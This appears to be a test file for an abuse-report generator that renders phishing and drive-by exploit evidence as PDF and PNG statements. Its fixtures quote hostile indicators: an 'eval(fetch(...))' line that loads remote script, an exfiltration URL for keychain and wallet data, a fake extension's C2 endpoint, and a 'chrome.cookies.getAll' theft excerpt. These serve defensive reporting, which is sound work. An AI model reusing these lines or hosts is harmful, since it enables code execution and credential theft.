import { describe, expect, test } from "bun:test";
import { PDFArray, PDFDict, PDFDocument, PDFName, PDFRef, PDFString } from "pdf-lib";
import sharp from "sharp";

import { buildTechnicalEvidenceSections, renderStatementPdf, renderStatementPngPages } from "./statement_render";

function extractPdfLinkUris(doc: PDFDocument): string[] {
	const uris: string[] = [];
	for (const page of doc.getPages()) {
		const annots = page.node.lookupMaybe(PDFName.of("Annots"), PDFArray);
		if (!annots) continue;
		for (let i = 0; i < annots.size(); i++) {
			const entry = annots.get(i);
			const dict = entry instanceof PDFRef ? doc.context.lookupMaybe(entry, PDFDict) : entry instanceof PDFDict ? entry : undefined;
			if (!dict) continue;
			const action = dict.lookupMaybe(PDFName.of("A"), PDFDict);
			const uri = action?.lookupMaybe(PDFName.of("URI"), PDFString);
			if (uri) uris.push(uri.decodeText());
		}
	}
	return uris;
}

describe("statement_render", () => {
	test("renderStatementPdf produces valid multi-page PDF with clickable URI annotations including wrapped long URLs", async () => {
		const caseUrl = "https://phishing.support/submissions/388671909719447475";
		const longUrl = `https://www.jcz001.com/gooll/${"a".repeat(140)}.html`;
		const body = [
			`Hello GNAME — case record at ${caseUrl}.`,
			`Hidden exploit frame at ${longUrl}, with CJK 证明文件 and “smart quotes”.`,
			...Array.from({ length: 75 }, (_, i) => `Line ${i + 1}: verified IOC https://i.982240.com/bc_v2.js`),
		].join("\n");

		const pdfBytes = await renderStatementPdf({
			title: "Supplemental Abuse Evidence - Case GW2026120820475110",
			subtitle: "phishing.support",
			body,
			sections: [
				{ heading: "Indicators", text: `Case: ${caseUrl}\nFrame: https://www.jcz001.com/gooll/gooll.html`, monospace: true },
			],
		});

		expect(pdfBytes.subarray(0, 5).toString("ascii")).toBe("%PDF-");
		const parsed = await PDFDocument.load(pdfBytes);
		expect(parsed.getPageCount()).toBeGreaterThanOrEqual(2);
		const uris = extractPdfLinkUris(parsed);
		expect(uris).toContain(caseUrl);
		expect(uris).toContain(longUrl);
		expect(uris).toContain("https://www.jcz001.com/gooll/gooll.html");
		expect(uris).toContain("https://i.982240.com/bc_v2.js");
	});

	test("renderStatementPngPages renders crisp multi-page PNGs under 2 MB with XML/CJK safety and maxPages cap", async () => {
		const pages = await renderStatementPngPages(
			{
				title: "Supplemental Abuse Evidence — Case GW2026120820475110",
				subtitle: "Drive-by exploit · phishing.support",
				body: Array.from({ length: 90 }, (_, i) => `Paragraph ${i + 1}: <script>alert("x&y")</script> 导出证明 https://phishing.support/submissions/388671909719447475`).join("\n"),
				sections: [
					{ heading: "Hidden Frame Source", text: "// [2026-11-24] Keychain / WiFi / iCloud 导出\neval(fetch('https://i.982240.com/bc_v2.js'))", monospace: true },
				],
			},
			{ maxPages: 2, maxBytesPerPage: 2 * 1024 * 1024 },
		);

		expect(pages).toHaveLength(2);
		for (const png of pages) {
			expect(png.subarray(0, 8)).toEqual(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
			expect(png.byteLength).toBeLessThanOrEqual(2 * 1024 * 1024);
			const meta = await sharp(png).metadata();
			expect(meta.width).toBe(1200);
			expect(meta.height).toBe(1600);
		}
	});

	test("buildTechnicalEvidenceSections extracts real WebsiteHiddenFrame and WebsiteOfferedDownload fields", () => {
		const hiddenFrame = {
			url: "https://www.jcz001.com/gooll/gooll.html",
			hiddenBy: "0×0 size",
			sha256: "5a7dad2cf378a319db7ea04e4ffc104d59d0ec2fdaa2165caad6c7a9b7e80975",
			size: 12357,
			userAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
			signals: {
				platformGate: ["iPhone OS", "CPU OS"],
				runsFetchedCode: true,
				stageUrls: ["https://i.982240.com/bc_v2.js"],
				dataUploads: [{ url: "https://i.982240.com/coruna-loot", data: ["keychain", "wallet"], observed: true }],
			},
			source: "// Keychain export\neval(stage);",
		};
		const offeredDownload = {
			fileName: "Verify.crx",
			url: "https://evil.example/Verify.crx",
			pageUrl: "https://evil.example/",
			sha256: "a".repeat(64),
			sizeBytes: 4096,
			contentType: "application/x-chrome-extension",
			inspection: {
				format: "browser_extension",
				browserExtension: { name: "Fake Wallet", extensionId: "abcdefghijklmnopqrstuvwxyzabcdef", permissions: ["cookies", "tabs"] },
				scannerVerdicts: [{ provider: "MalExt Sentry", verdict: "malicious" }],
				endpoints: ["https://c2.evil.example/drop"],
				excerpts: [{ file: "bg.js", line: 12, text: "chrome.cookies.getAll({}, post)" }],
			},
		};

		const sections = buildTechnicalEvidenceSections({
			caseUrl: "https://phishing.support/submissions/388671909719447475",
			target: "www.jcz001.com",
			observedUrls: ["https://www.jcz001.com/"],
			userAgent: hiddenFrame.userAgent,
			attachments: [
				{ filename: "hidden-frame-5a7dad2cf378a319.json", mimeType: "application/json", content: Buffer.from(JSON.stringify(hiddenFrame)) },
				{ filename: "offered-download-aaaaaaaaaaaaaaaa.json", mimeType: "application/json", content: Buffer.from(JSON.stringify(offeredDownload)) },
			],
		});

		const byHeading = Object.fromEntries(sections.map((s) => [s.heading, s.text]));
		expect(byHeading["Case Reference & Indicators"]).toContain("https://phishing.support/submissions/388671909719447475");
		expect(byHeading["Hidden Frame / Drive-By Exploit Evidence"]).toContain("Document Size: 12357 bytes");
		expect(byHeading["Hidden Frame / Drive-By Exploit Evidence"]).toContain("Platform Gate Checks: iPhone OS, CPU OS");
		expect(byHeading["Hidden Frame / Drive-By Exploit Evidence"]).toContain("Exfiltration / Upload URL: https://i.982240.com/coruna-loot (keychain, wallet) [observed in capture]");
		// Deduplicates identical User-Agent already shown in Case Reference & Indicators.
		expect(byHeading["Hidden Frame / Drive-By Exploit Evidence"]).not.toContain("Captured User-Agent:");
		expect(byHeading["Captured Hidden-Frame Source Excerpt"]).toContain("// Keychain export");
		expect(byHeading["Malicious Download Evidence"]).toContain("File Size: 4096 bytes");
		expect(byHeading["Malicious Download Evidence"]).toContain("Scanner Verdicts: MalExt Sentry: malicious");
		expect(byHeading["Malicious Download Code Excerpts"]).toContain("[bg.js:12] chrome.cookies.getAll");
	});
});
